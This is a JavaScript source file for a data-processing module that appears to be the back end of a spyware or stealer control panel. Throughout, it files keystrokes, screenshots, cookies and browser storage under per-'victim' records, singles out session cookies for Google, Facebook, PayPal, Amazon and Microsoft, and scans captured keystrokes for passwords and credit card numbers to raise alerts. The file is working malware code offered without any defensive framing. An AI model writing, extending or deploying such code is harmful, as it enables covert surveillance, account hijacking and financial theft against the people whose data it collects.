const fs = require('fs');
const path = require('path');

class DataProcessor {
    constructor() {
        this.dataDir = path.join(__dirname, '../../data-storage');
        this.ensureDirectories();
    }
    
    ensureDirectories() {
        const directories = [
            'victims',
            'credentials',
            'sessions',
            'surveillance/keystrokes',
            'surveillance/screenshots',
            'surveillance/network-data',
            'alerts'
        ];
        
        directories.forEach(dir => {
            const fullPath = path.join(this.dataDir, dir);
            if (!fs.existsSync(fullPath)) {
                fs.mkdirSync(fullPath, { recursive: true });
            }
        });
    }
    
    processKeystrokes(clientId, keystrokeData) {
        const { victimId, keystrokes } = keystrokeData;
        const filePath = path.join(this.dataDir, `surveillance/keystrokes/${victimId}.json`);
        
        let existingData = { keystrokes: [] };
        try {
            existingData = JSON.parse(fs.readFileSync(filePath, 'utf8'));
        } catch (error) {
            // File doesn't exist or is corrupt
        }
        
        // Add new keystrokes
        existingData.keystrokes.push(...keystrokes);
        existingData.lastUpdated = new Date().toISOString();
        
        // Save to file
        fs.writeFileSync(filePath, JSON.stringify(existingData, null, 2));
        
        // Check for passwords or sensitive data
        this.analyzeKeystrokesForSensitiveData(victimId, keystrokes);
        
        console.log(`⌨️  Processed ${keystrokes.length} keystrokes for ${victimId}`);
    }
    
    processScreenshot(clientId, screenshotData) {
        const { victimId, screenshot, timestamp } = screenshotData;
        const filePath = path.join(this.dataDir, `surveillance/screenshots/${victimId}.json`);
        
        const screenshotRecord = {
            victimId,
            timestamp,
            screenshot, // Base64 encoded image
            size: screenshot.length
        };
        
        // Save individual screenshot
        fs.writeFileSync(filePath, JSON.stringify(screenshotRecord, null, 2));
        
        // Update latest screenshot reference
        const latestPath = path.join(this.dataDir, 'surveillance/screenshots/latest.json');
        let latestData = {};
        try {
            latestData = JSON.parse(fs.readFileSync(latestPath, 'utf8'));
        } catch (error) {
            latestData = {};
        }
        
        latestData[victimId] = {
            timestamp,
            victimId
        };
        
        fs.writeFileSync(latestPath, JSON.stringify(latestData, null, 2));
        
        console.log(`📸 Processed screenshot for ${victimId}`);
    }
    
    processSessionData(clientId, sessionData) {
        const { victimId, cookies, localStorage, sessionStorage } = sessionData;
        const filePath = path.join(this.dataDir, `sessions/${victimId}.json`);
        
        const sessionRecord = {
            victimId,
            capturedAt: new Date().toISOString(),
            cookies: this.parseCookies(cookies),
            localStorage: JSON.parse(localStorage || '{}'),
            sessionStorage: JSON.parse(sessionStorage || '{}')
        };
        
        fs.writeFileSync(filePath, JSON.stringify(sessionRecord, null, 2));
        
        // Update active sessions
        this.updateActiveSessions(victimId, sessionRecord);
        
        console.log(`🍪 Processed session data for ${victimId}`);
    }
    
    processBrowserData(clientId, browserData) {
        const { victimId, ...data } = browserData;
        const filePath = path.join(this.dataDir, `victims/${victimId}.json`);
        
        let victimProfile = {};
        try {
            victimProfile = JSON.parse(fs.readFileSync(filePath, 'utf8'));
        } catch (error) {
            victimProfile = { victimId };
        }
        
        // Merge new data
        Object.assign(victimProfile, data);
        victimProfile.lastSeen = new Date().toISOString();
        
        fs.writeFileSync(filePath, JSON.stringify(victimProfile, null, 2));
        
        console.log(`🌐 Updated browser data for ${victimId}`);
    }
    
    parseCookies(cookieString) {
        const cookies = {};
        if (cookieString) {
            cookieString.split(';').forEach(cookie => {
                const [name, value] = cookie.trim().split('=');
                if (name && value) {
                    cookies[name] = value;
                }
            });
        }
        return cookies;
    }
    
    updateActiveSessions(victimId, sessionData) {
        const activeSessionsPath = path.join(this.dataDir, 'sessions/active-cookies.json');
        let activeSessions = {};
        
        try {
            activeSessions = JSON.parse(fs.readFileSync(activeSessionsPath, 'utf8'));
        } catch (error) {
            activeSessions = {};
        }
        
        // Extract valuable sessions (Google, Facebook, etc.)
        const valuableSessions = this.extractValuableSessions(sessionData.cookies);
        
        activeSessions[victimId] = {
            victimId,
            lastUpdated: new Date().toISOString(),
            valuableSessions,
            cookieCount: Object.keys(sessionData.cookies).length
        };
        
        fs.writeFileSync(activeSessionsPath, JSON.stringify(activeSessions, null, 2));
    }
    
    extractValuableSessions(cookies) {
        const valuable = {};
        const valuableDomains = ['google', 'facebook', 'paypal', 'amazon', 'microsoft'];
        
        Object.entries(cookies).forEach(([name, value]) => {
            valuableDomains.forEach(domain => {
                if (name.toLowerCase().includes(domain)) {
                    if (!valuable[domain]) valuable[domain] = {};
                    valuable[domain][name] = value.substring(0, 50) + '...'; // Truncate
                }
            });
        });
        
        return valuable;
    }
    
    analyzeKeystrokesForSensitiveData(victimId, keystrokes) {
        const sensitivePatterns = [
            { pattern: /password|pwd|pass/i, type: 'password_field' },
            { pattern: /credit.?card|cc.?number|card.?number/i, type: 'credit_card' },
            { pattern: /\b\d{3}[-.]?\d{3}[-.]?\d{4}\b/, type: 'phone_number' },
            { pattern: /\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b/, type: 'email' }
        ];
        
        keystrokes.forEach(keystroke => {
            sensitivePatterns.forEach(({ pattern, type }) => {
                if (pattern.test(keystroke.target) || pattern.test(keystroke.value)) {
                    this.createAlert(victimId, type, keystroke);
                }
            });
        });
    }
    
    createAlert(victimId, type, data) {
        const alert = {
            id: 'alert_' + Date.now(),
            victimId,
            type,
            severity: this.getAlertSeverity(type),
            message: this.getAlertMessage(type, data),
            timestamp: new Date().toISOString(),
            data: data
        };
        
        // Save to alerts file
        const alertsPath = path.join(this.dataDir, 'alerts/active-alerts.json');
        let activeAlerts = [];
        
        try {
            activeAlerts = JSON.parse(fs.readFileSync(alertsPath, 'utf8'));
        } catch (error) {
            activeAlerts = [];
        }
        
        activeAlerts.push(alert);
        fs.writeFileSync(alertsPath, JSON.stringify(activeAlerts, null, 2));
        
        // Also add to history
        const historyPath = path.join(this.dataDir, 'alerts/alert-history.json');
        let alertHistory = [];
        
        try {
            alertHistory = JSON.parse(fs.readFileSync(historyPath, 'utf8'));
        } catch (error) {
            alertHistory = [];
        }
        
        alertHistory.push(alert);
        fs.writeFileSync(historyPath, JSON.stringify(alertHistory, null, 2));
        
        console.log(`🚨 New alert: ${type} for ${victimId}`);
    }
    
    getAlertSeverity(type) {
        const severities = {
            'password_field': 'high',
            'credit_card': 'critical',
            'phone_number': 'medium',
            'email': 'low'
        };
        return severities[type] || 'low';
    }
    
    getAlertMessage(type, data) {
        const messages = {
            'password_field': 'Password field detected',
            'credit_card': 'Possible credit card number entered',
            'phone_number': 'Phone number detected',
            'email': 'Email address entered'
        };
        return messages[type] || 'Sensitive data detected';
    }
}

module.exports = new DataProcessor();